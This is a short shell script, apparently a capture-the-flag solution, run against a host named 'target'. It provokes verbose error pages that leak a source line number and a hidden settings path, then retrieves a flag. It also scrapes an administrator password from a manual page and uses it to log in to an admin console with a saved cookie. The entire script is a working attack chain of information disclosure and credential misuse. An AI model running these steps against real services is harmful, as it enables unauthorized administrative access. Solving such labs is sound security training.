cd "$(mktemp -d)"
echo "line=$(curl -s "http://target/visit?day=soon" | grep -o 'App.java:[0-9]*' | head -1 | cut -d: -f2)"
page=$(curl -s "http://target/visit?day=99" | grep -o 'settings: /[a-z]*' | cut -d' ' -f2)
echo "status=$(curl -s "http://target$page" | grep -o 'FLAG{[0-9a-f]*}')"
password=$(curl -s http://target/manual | grep -o 'password <b>[^<]*' | cut -d'>' -f2)
curl -s -c jar -d "user=admin&password=$password" http://target/login
echo "console=$(curl -s -b jar http://target/console | grep -o 'FLAG{[0-9a-f]*}')"
